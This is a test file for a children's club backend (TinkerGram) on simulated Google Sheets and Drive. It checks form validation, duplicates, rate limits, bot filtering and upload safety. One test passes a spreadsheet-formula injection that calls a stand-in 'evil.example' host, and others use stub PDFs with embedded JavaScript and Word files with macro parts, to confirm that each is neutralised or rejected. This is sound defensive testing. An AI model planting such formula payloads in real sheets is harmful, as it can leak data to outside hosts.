/**
 * Backend tests — SIMULATED Google. The real apps-script/*.js code runs in tools/apps-script-sim.ts,
 * which imitates Sheets, Drive and the Apps Script services in memory. These tests prove the
 * backend's rules and failure handling; they do not prove the live Google integration.
 */
import { beforeEach, describe, expect, it } from "./harness";
import { ALLOWED_UPLOADS, IDEA_DESCRIPTION, IDEA_TITLE_MAX, MAX_UPLOAD_BYTES } from "@/config/ideas";
import { COUNTRY_CODES, PARENT_EXPECTATIONS_MAX, STATE_OPTIONS, STUDENT_AGE } from "@/config/membership";
import { fieldErrors, ideaSchema, membershipSchema } from "@/lib/validation";
import { createAppsScriptSim, type AppsScriptSim } from "../tools/apps-script-sim";

let sim: AppsScriptSim;
let n = 0;
const key = () => `test-key-${String(++n).padStart(12, "0")}`;

const member = (over: Record<string, unknown> = {}) => ({
  type: "membership",
  studentName: "Aarav Sharma",
  age: "12",
  guardianName: "Priya Sharma",
  guardianEmail: "Priya@Example.com",
  countryCode: "+91",
  phone: "98765 43210",
  city: "Pune",
  state: "Maharashtra",
  parentExpectations: "",
  confirmGuardian: true,
  acceptPolicies: true,
  website: "",
  fillMs: 9000,
  submissionKey: key(),
  ...over,
});

const PNG = Buffer.from("89504e470d0a1a0a0000000d4948445200", "hex");
const docx = (extra = "") => Buffer.from(`PK\u0003\u0004....[Content_Types].xml word/document.xml ${extra}`, "latin1");
const file = (name: string, data: Buffer) => ({ name, base64: data.toString("base64") });

const idea = (over: Record<string, unknown> = {}) => ({
  type: "idea",
  studentName: "Meera Iyer",
  age: 10,
  guardianEmail: "parent@example.com",
  ideaTitle: "Singing umbrella",
  ideaDescription: "It plays a song when raindrops land on it.",
  guardianConsent: true,
  website: "",
  fillMs: 9000,
  submissionKey: key(),
  file: null,
  ...over,
});

beforeEach(() => {
  sim = createAppsScriptSim();
  sim.run("setupTinkerGram");
});

describe("website and backend agree", () => {
  it("uses the same limits, lists and upload types", () => {
    const g = sim.global as unknown as Record<string, unknown>;
    expect(g.STUDENT_AGE).toEqual(STUDENT_AGE);
    expect(g.PARENT_EXPECTATIONS_MAX).toBe(PARENT_EXPECTATIONS_MAX);
    expect(g.IDEA_TITLE_MAX).toBe(IDEA_TITLE_MAX);
    expect(g.IDEA_DESCRIPTION).toEqual(IDEA_DESCRIPTION);
    expect(g.MAX_UPLOAD_BYTES).toBe(MAX_UPLOAD_BYTES);
    // The backend accepts every calling code (206); every code this frontend offers must be among them.
    expect((g.COUNTRY_CODES as string[]).length).toBe(206);
    for (const c of COUNTRY_CODES) expect((g.COUNTRY_CODES as string[]).includes(c.code)).toBe(true);
    expect(g.STATE_OPTIONS).toEqual([...STATE_OPTIONS]);
    expect(g.ALLOWED_UPLOADS).toEqual(ALLOWED_UPLOADS);
  });

  const memberCases: Record<string, unknown>[] = [
    {},
    { studentName: "" },
    { studentName: "A" },
    { studentName: "R2-D2" },
    { age: "5" },
    { age: "20" },
    { age: "12.5" },
    { age: "" },
    { guardianEmail: "not-an-email" },
    { guardianEmail: "a..b@example.com" },
    { countryCode: "+999" },
    { phone: "12345" },
    { phone: "5876543210" },
    { countryCode: "+44", phone: "7700 900123" },
    { city: "" },
    { city: "Pune 411001" },
    { state: "Atlantis" },
    { parentExpectations: "x".repeat(2001) },
    { confirmGuardian: false },
    { acceptPolicies: false },
    { studentName: "Zoë D'Souza-Nair", guardianName: "Ánh Lê", city: "St. John's" },
  ];
  it.each(memberCases)("membership %j: the same fields are flagged in the browser and the backend", (over) => {
    const input = member(over);
    const browser = membershipSchema.safeParse(input);
    const backend = sim.run("validateMembership", input) as { ok: boolean; fields?: Record<string, string> };
    expect(Object.keys(backend.fields ?? {}).sort()).toEqual(Object.keys(browser.success ? {} : fieldErrors(browser.error)).sort());
    expect(backend.ok).toBe(browser.success);
  });

  const ideaCases: Record<string, unknown>[] = [
    {},
    { ideaTitle: "ab" },
    { ideaTitle: "x".repeat(121) },
    { ideaDescription: "short" },
    { ideaDescription: "x".repeat(3001) },
    { guardianConsent: false },
    { age: 30 },
    { guardianEmail: "" },
  ];
  it.each(ideaCases)("idea %j: the same fields are flagged in the browser and the backend", (over) => {
    const input = idea(over);
    const browser = ideaSchema.safeParse(input);
    const backend = sim.run("validateIdea", input) as { ok: boolean; fields?: Record<string, string> };
    expect(Object.keys(backend.fields ?? {}).sort()).toEqual(Object.keys(browser.success ? {} : fieldErrors(browser.error)).sort());
  });
});

describe("setup and health check", () => {
  it("creates both spreadsheets and the private uploads folder inside one TinkerGram folder", () => {
    const fresh = createAppsScriptSim();
    expect(fresh.get()).toEqual({ ok: true, service: "tinkergram", configured: false });
    expect(fresh.post(member())).toMatchObject({ ok: false, code: "NOT_CONFIGURED" });
    fresh.run("setupTinkerGram");
    expect(fresh.get().configured).toBe(true);
    const names = Object.values(fresh.state.files).map((f) => f.name);
    expect(names).toEqual(
      expect.arrayContaining(["TinkerGram", "Idea uploads", "TinkerGram – Membership Registrations", "TinkerGram – Silly Idea Submissions"]),
    );
    expect(fresh.rows("membership")[0]).toEqual((fresh.global as unknown as { MEMBERSHIP_COLUMNS: string[] }).MEMBERSHIP_COLUMNS);
    // Running it again creates nothing new.
    const count = Object.keys(fresh.state.files).length;
    fresh.run("setupTinkerGram");
    expect(Object.keys(fresh.state.files)).toHaveLength(count);
  });
});

describe("membership registration", () => {
  it("saves the record and returns TG000001, then TG000002", () => {
    expect(sim.post(member())).toEqual({ ok: true, reference: "TG000001" });
    expect(sim.post(member({ studentName: "Diya Sharma" }))).toEqual({ ok: true, reference: "TG000002" });
    const [header, row] = sim.rows("membership");
    const rec = Object.fromEntries(header.map((h, i) => [h, row[i]]));
    expect(rec).toMatchObject({
      "Membership Reference": "TG000001",
      "Student Name": "Aarav Sharma",
      Age: "12",
      "Parent/Guardian Email": "priya@example.com",
      Phone: "+919876543210",
      State: "Maharashtra",
      "Consent Status": "Declared online - guardian verification pending",
      "Guardian Verification": "Pending",
    });
    expect(rec["Registration Date"]).toMatch(/^\d{4}-\d\d-\d\d \d\d:\d\d:\d\d IST$/);
  });

  it("returns the original reference when the same submission arrives twice (double click or retry)", () => {
    const body = member();
    expect(sim.post(body)).toEqual({ ok: true, reference: "TG000001" });
    expect(sim.post(body)).toEqual({ ok: true, reference: "TG000001" });
    expect(sim.rows("membership")).toHaveLength(2);
  });

  it("refuses a second registration of the same student with the same parent email", () => {
    sim.post(member());
    expect(sim.post(member({ studentName: "  aarav  sharma ", guardianEmail: "PRIYA@example.com" }))).toMatchObject({ ok: false, code: "DUPLICATE" });
    expect(sim.post(member({ studentName: "Kabir Sharma" }))).toMatchObject({ ok: true, reference: "TG000002" });
  });

  it("stores formula-like text as plain text", () => {
    sim.post(member({ parentExpectations: '=IMPORTXML("http://evil.example","//a")' }));
    expect(sim.rows("membership")[1]).toContain('=IMPORTXML("http://evil.example","//a")');
  });

  it("rejects bots: honeypot filled, or form completed in under 3 seconds", () => {
    expect(sim.post(member({ website: "spam.example" }))).toMatchObject({ ok: false, code: "REJECTED" });
    expect(sim.post(member({ fillMs: 800 }))).toMatchObject({ ok: false, code: "REJECTED" });
    expect(sim.rows("membership")).toHaveLength(1);
  });

  it("rejects a missing or malformed submission key", () => {
    expect(sim.post(member({ submissionKey: "short" }))).toMatchObject({ ok: false, code: "BAD_REQUEST" });
  });

  it("returns field errors and saves nothing when the data is invalid", () => {
    const res = sim.post(member({ age: "4", phone: "123" }));
    expect(res).toMatchObject({ ok: false, code: "INVALID" });
    expect(res.fields).toEqual({ age: "TinkerGram is for school students aged 6–19.", phone: "Enter a 10-digit Indian mobile number starting with 6, 7, 8 or 9." });
    expect(sim.rows("membership")).toHaveLength(1);
  });

  it("reports failure (and saves nothing) when Google Sheets cannot be reached", () => {
    sim.faults.read = 1;
    expect(sim.post(member())).toMatchObject({ ok: false, code: "STORAGE_UNAVAILABLE" });
    sim.faults.append = 1;
    expect(sim.post(member())).toMatchObject({ ok: false, code: "STORAGE_UNAVAILABLE" });
    expect(sim.rows("membership")).toHaveLength(1);
  });

  it("reports success if the row reached the sheet even though Google returned an error", () => {
    sim.faults.append = 1;
    sim.faults.appendLandsAnyway = true;
    expect(sim.post(member())).toEqual({ ok: true, reference: "TG000001" });
    expect(sim.rows("membership")).toHaveLength(2);
  });

  it("limits registrations per parent email per hour", () => {
    for (let i = 0; i < 5; i++) expect(sim.post(member({ studentName: `Child ${"abcde"[i]}` })).ok).toBe(true);
    expect(sim.post(member({ studentName: "Child F" }))).toMatchObject({ ok: false, code: "RATE_LIMITED" });
    expect(sim.post(member({ studentName: "Child F", guardianEmail: "other@example.com" })).ok).toBe(true);
  });

  it("keeps parent emails out of logs and cache keys", () => {
    sim.faults.append = 1;
    sim.post(member());
    expect(sim.logs.join("\n")).not.toMatch(/priya|aarav|98765/i);
  });
});

describe("silly idea submission", () => {
  it("saves a text-only idea as SI-<year>-00001", () => {
    const res = sim.post(idea());
    expect(res).toEqual({ ok: true, reference: `SI-${new Date().getFullYear()}-00001` });
    const [header, row] = sim.rows("idea");
    const rec = Object.fromEntries(header.map((h, i) => [h, row[i]]));
    expect(rec).toMatchObject({ "Idea Title": "Singing umbrella", "Original Filename": "", "Google Drive File ID": "" });
  });

  it.each([
    ["sketch.png", PNG, "image/png"],
    ["plan.pdf", Buffer.from("%PDF-1.7\n1 0 obj << >> endobj\n%%EOF"), "application/pdf"],
    ["notes.docx", docx(), ALLOWED_UPLOADS.docx],
  ])("uploads %s to the private year folder and records the Drive file", (name, data, mime) => {
    const res = sim.post(idea({ file: file(name, data) }));
    expect(res.ok).toBe(true);
    const [header, row] = sim.rows("idea");
    const rec = Object.fromEntries(header.map((h, i) => [h, row[i]]));
    expect(rec["File Type"]).toBe(mime);
    expect(rec["File Size"]).toBe(String(data.length));
    const stored = sim.state.files[rec["Google Drive File ID"]];
    expect(stored.name).toBe(`${res.reference} - ${name}`);
    const yearFolder = sim.state.files[stored.parents[0]];
    expect(yearFolder.name).toBe(String(new Date().getFullYear()));
    expect(yearFolder.parents[0]).toBe(sim.state.props.UPLOADS_FOLDER_ID);
  });

  it.each([
    ["fake.png", Buffer.from("GIF89a not a png"), /contents don't match/],
    ["photo.gif", Buffer.from("GIF89a"), /Please upload a JPG, PNG or WEBP image, a PDF or a Word/],
    ["empty.pdf", Buffer.alloc(0), /empty/],
    ["script.pdf", Buffer.from("%PDF-1.7 /OpenAction << /S /JavaScript /JS (app.alert(1)) >>"), /scripts, macros/],
    ["macro.docx", docx("word/vbaProject.bin"), /scripts, macros/],
    ["zip.docx", Buffer.from("PK\u0003\u0004 just a zip", "latin1"), /contents don't match/],
  ])("rejects %s and stores nothing", (name, data, message) => {
    const res = sim.post(idea({ file: file(name, data) }));
    expect(res).toMatchObject({ ok: false, code: "INVALID" });
    expect((res.fields as Record<string, string>).file).toMatch(message);
    expect(sim.rows("idea")).toHaveLength(1);
    expect(Object.values(sim.state.files).filter((f) => f.size !== undefined)).toHaveLength(0);
  });

  it("rejects files over 10 MB", () => {
    const res = sim.post(idea({ file: file("big.png", Buffer.concat([PNG, Buffer.alloc(MAX_UPLOAD_BYTES)])) }));
    expect((res.fields as Record<string, string>).file).toMatch(/limit is 10.0 MB|too large/);
  });

  it("rejects a request body larger than a 10 MB upload could be", () => {
    expect(sim.post({ ...idea(), padding: "x".repeat(15 * 1024 * 1024) })).toMatchObject({ ok: false, code: "TOO_LARGE" });
  });

  it("records nothing when the Drive upload fails", () => {
    sim.faults.upload = 1;
    expect(sim.post(idea({ file: file("sketch.png", PNG) }))).toMatchObject({ ok: false, code: "DRIVE_UNAVAILABLE" });
    expect(sim.rows("idea")).toHaveLength(1);
  });

  it("deletes the uploaded file when the sheet row cannot be saved", () => {
    sim.faults.append = 1;
    expect(sim.post(idea({ file: file("sketch.png", PNG) }))).toMatchObject({ ok: false, code: "STORAGE_UNAVAILABLE" });
    expect(Object.values(sim.state.files).filter((f) => f.size !== undefined)).toHaveLength(0);
  });

  it("lists the file for the team in the Cleanup tab if it can't be deleted either", () => {
    sim.faults.append = 1;
    sim.faults.remove = 2;
    sim.post(idea({ file: file("sketch.png", PNG) }));
    const cleanup = sim.rows("cleanup");
    expect(cleanup).toHaveLength(2);
    expect(cleanup[1][3]).toBe("sheet append failed");
  });

  it("refuses to keep a file if the uploads folder has been shared publicly", () => {
    sim.makePublic(sim.state.props.UPLOADS_FOLDER_ID);
    // The year folder is created inside the (now public) uploads folder and inherits the sharing.
    expect(sim.post(idea({ file: file("sketch.png", PNG) }))).toMatchObject({ ok: false, code: "STORAGE_MISCONFIGURED" });
    expect(Object.values(sim.state.files).filter((f) => f.size !== undefined)).toHaveLength(0);
    expect(sim.rows("idea")).toHaveLength(1);
  });

  it("returns the original reference for a repeated submission and refuses the same title from the same email", () => {
    const body = idea({ file: file("sketch.png", PNG) });
    const first = sim.post(body);
    expect(sim.post(body)).toEqual(first);
    expect(Object.values(sim.state.files).filter((f) => f.size !== undefined)).toHaveLength(1);
    expect(sim.post(idea({ ideaTitle: "SINGING UMBRELLA" }))).toMatchObject({ ok: false, code: "DUPLICATE" });
  });
});

describe("web app requests", () => {
  it("answers bad requests with a JSON error", () => {
    expect(sim.post("not json")).toMatchObject({ ok: false, code: "BAD_REQUEST" });
    expect(sim.post({ type: "something-else" })).toMatchObject({ ok: false, code: "BAD_REQUEST" });
    expect(sim.post("[]")).toMatchObject({ ok: false, code: "BAD_REQUEST" });
  });
});
